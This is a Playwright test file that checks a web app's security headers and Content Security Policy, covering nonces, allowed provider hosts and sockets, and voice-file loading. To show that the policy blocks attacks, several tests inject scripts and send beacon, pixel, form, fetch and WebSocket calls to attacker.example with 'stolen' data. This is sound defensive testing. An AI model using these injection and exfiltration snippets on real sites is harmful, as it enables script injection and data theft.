// The security headers and the Content Security Policy, as a browser enforces them (docs/adr/0074).
// Needs no account, so it runs against a deployed server too, where the pages are the built ones and
// Cloudflare serves the static files.
import { SESSION_CLOSE_CODES, SESSION_SUBPROTOCOL } from "@earshot/core";
import { providerEndpoints } from "@earshot/core/provider-endpoints";
import type { Page } from "@playwright/test";
import { OFFERED_PROVIDERS } from "../lib/keys/offered";
import { loseScripts } from "./support/scripts";
import { expect, test } from "./support/test";

// The browser finds no such hosts, so nothing here reaches Deepgram. It asks the policy first.
test.use({
  launchOptions: {
    args: ["--host-resolver-rules=MAP *.deepgram.com ~NOTFOUND, MAP *.example ~NOTFOUND"],
  },
});

const PAGES = ["/", "/sign-in", "/demo", "/pilot", "/design", "/no/such/page"];
/** A page with plenty on it, for a script that gets in to start from. */
const TARGET = "/demo";

/** Every address of the AI providers people can use: what a debrief calls, and what it streams to. */
const PROVIDERS = OFFERED_PROVIDERS.flatMap(({ id }) => providerEndpoints(id));
const CALLS = PROVIDERS.filter((address) => address.startsWith("https:"));
const SOCKETS = PROVIDERS.filter((address) => address.startsWith("wss:"));

/** What `pattern` captured, each time it matched. */
const captured = (text: string, pattern: RegExp) =>
  [...text.matchAll(pattern)].map((match) => match[1]);

for (const path of PAGES) {
  test(`${path} sends a policy whose nonce is its own, and every script on it carries it`, async ({
    request,
  }) => {
    const seen = new Set<string | undefined>();
    for (let visit = 0; visit < 2; visit += 1) {
      const response = await request.get(path);
      const policy = response.headers()["content-security-policy"] ?? "";
      const [nonce, ...others] = captured(policy, /'nonce-([^']+)'/g);
      expect(nonce).toBeTruthy();
      expect(others).toEqual([]);
      seen.add(nonce);
      const inline = captured(
        await response.text(),
        /<script(?![^>]*\bsrc=)[^>]*?\bnonce="([^"]*)"/g,
      );
      expect(inline.length, "the page has inline scripts, and they have a nonce").toBeGreaterThan(
        1,
      );
      expect(new Set(inline)).toEqual(new Set([nonce]));
      expect(await response.text()).not.toMatch(/<script(?![^>]*\b(?:src|nonce)=)/);
    }
    expect(seen.size, "a nonce is used once").toBe(2);
  });
}

test("pages, API answers, redirects and static files all send the security headers", async ({
  request,
}) => {
  for (const path of [
    "/",
    "/no/such/page",
    "/api/auth/get-session",
    "/home",
    "/vad/vad.worklet.bundle.min.js",
  ]) {
    const headers = (await request.get(path, { maxRedirects: 0 })).headers();
    expect(headers, path).toMatchObject({
      "x-content-type-options": "nosniff",
      "referrer-policy": "same-origin",
      "x-frame-options": "DENY",
      "cross-origin-opener-policy": "same-origin",
      "cross-origin-resource-policy": "same-origin",
    });
    expect(headers["permissions-policy"], path).toContain("microphone=(self)");
  }
  const api = (await request.get("/api/auth/get-session")).headers();
  expect(api["content-security-policy"]).toContain("default-src 'none'");
  expect(api["content-security-policy"]).not.toContain("script-src");
});

/** Runs `attack` in the page, and waits until exactly these directives have each stopped something. */
async function expectStopped(page: Page, directives: readonly string[], attack: () => unknown) {
  await page.evaluate(() => {
    const seen: string[] = [];
    Object.assign(window, { stopped: seen });
    document.addEventListener("securitypolicyviolation", (event) => {
      seen.push(event.effectiveDirective);
    });
  });
  await page.evaluate(attack);
  await expect
    .poll(async () =>
      (await page.evaluate(() => (window as unknown as { stopped: string[] }).stopped)).sort(),
    )
    .toEqual([...directives].sort());
}

test("Earshot's own inline script sets the picked theme before the page shows", async ({
  page,
}) => {
  await page.addInitScript(() => localStorage.setItem("theme", "dark"));
  // Without the script files, only the inline script can have set it.
  await loseScripts(page);
  await page.goto("/");
  await expect(page.locator("html")).toHaveAttribute("data-theme", "dark");
});

const ran = (page: Page) => page.evaluate(() => "ran" in window);

test("a script that gets into a page doesn't run", async ({ page, policyViolations }) => {
  await page.goto(TARGET);
  await expectStopped(page, ["script-src-elem"], () => {
    const script = document.createElement("script");
    script.textContent = "window.ran = true";
    document.body.appendChild(script);
  });
  await expectStopped(page, ["script-src-attr"], () => {
    const image = document.createElement("div");
    image.innerHTML = '<img src="/no-such-image" onerror="window.ran = true">';
    document.body.appendChild(image);
  });
  await expectStopped(page, ["script-src-elem"], () => {
    const script = document.createElement("script");
    script.src = "https://attacker.example/steal.js";
    document.body.appendChild(script);
  });
  expect(await ran(page)).toBe(false);
  // Chrome logs each one; they're what this test asked for.
  expect(policyViolations.splice(0)).toHaveLength(3);
});

test("a page can call only Earshot and the AI providers in use", async ({
  page,
  context,
  policyViolations,
}) => {
  const answered: string[] = [];
  const hosts = new Set([...CALLS, "https://attacker.example"].map((url) => new URL(url).hostname));
  await context.route(
    ({ hostname }) => hosts.has(hostname),
    async (route) => {
      answered.push(route.request().url());
      await route.fulfill({ json: {}, headers: { "access-control-allow-origin": "*" } });
    },
  );
  await page.goto(TARGET);
  const call = (address: string) =>
    page.evaluate(
      (url) =>
        fetch(url).then(
          () => "answered",
          () => "refused",
        ),
      address,
    );
  expect(CALLS.length).toBeGreaterThan(0);
  for (const address of CALLS) expect(await call(address), address).toBe("answered");
  expect(await call("https://api.groq.com/openai/v1/files")).toBe("refused");
  expect(await call("https://attacker.example/?key=stolen")).toBe("refused");
  await expectStopped(page, ["connect-src", "img-src", "form-action"], () => {
    navigator.sendBeacon("https://attacker.example/beacon", "stolen");
    new Image().src = "https://attacker.example/pixel?key=stolen";
    const form = document.createElement("form");
    form.action = "https://attacker.example/form";
    document.body.appendChild(form);
    form.submit();
  });
  expect(answered).toEqual(CALLS);
  expect(policyViolations.splice(0).length).toBeGreaterThanOrEqual(5);
});

/** Opens real sockets in the page and waits until each has closed: the close code of each. */
const closeCodes = (page: Page, addresses: readonly string[], subprotocol: string) =>
  page.evaluate(
    ([urls, protocol]) =>
      Promise.all(
        urls.map(
          (url) =>
            new Promise<number>((resolve) => {
              new WebSocket(url, protocol).onclose = ({ code }) => resolve(code);
            }),
        ),
      ),
    [addresses, subprotocol] as const,
  );

// The capture test with the real speech adapter answers its socket inside the page, where the browser
// never asks the policy. These are real sockets, and the edge Worker's answer is its own.
test("a page can open the two sockets a debrief needs, and no other", async ({
  page,
  request,
  policyViolations,
}) => {
  const policy = (await request.get(TARGET)).headers()["content-security-policy"] ?? "";
  const edges = captured(policy, /\s(wss?:\/\/[^\s;]+)/g).filter(
    (address) => !SOCKETS.includes(address ?? ""),
  );
  expect(edges, "the policy names one edge Worker").toHaveLength(1);

  await page.goto(TARGET);
  const session = `${edges[0]}/v1/sessions/00000000-0000-4000-8000-000000000000/ws`;
  expect(await closeCodes(page, [session], SESSION_SUBPROTOCOL)).toEqual([
    SESSION_CLOSE_CODES.ticket_refused.code,
  ]);
  expect(SOCKETS.length).toBeGreaterThan(0);
  await closeCodes(page, SOCKETS, "token");
  expect(policyViolations).toEqual([]);

  await expectStopped(page, ["connect-src", "connect-src"], () => {
    new WebSocket("wss://attacker.example/");
    new WebSocket("wss://api.deepgram.com/v1/speak");
  });
  expect(policyViolations.splice(0)).toHaveLength(2);
});

// Everything the capture screen loads beyond its own code: the recorder's worklet, and the
// hands-free voice detector's worklet, loader, WebAssembly and model.
test("the voice files load under the policy", async ({ page }) => {
  await page.goto(TARGET);
  const loaded = await page.evaluate(`(async () => {
    const context = new AudioContext();
    await context.audioWorklet.addModule("/voice/pcm16-capture.worklet.js");
    await context.audioWorklet.addModule("/vad/vad.worklet.bundle.min.js");
    const loader = await import("/vad/ort-wasm-simd-threaded.mjs");
    const wasm = await fetch("/vad/ort-wasm-simd-threaded.wasm");
    await WebAssembly.compile(await wasm.arrayBuffer());
    const model = await fetch("/vad/silero_vad_v6.onnx");
    return [typeof loader.default, wasm.status, model.status];
  })()`);
  expect(loaded).toEqual(["function", 200, 200]);
});
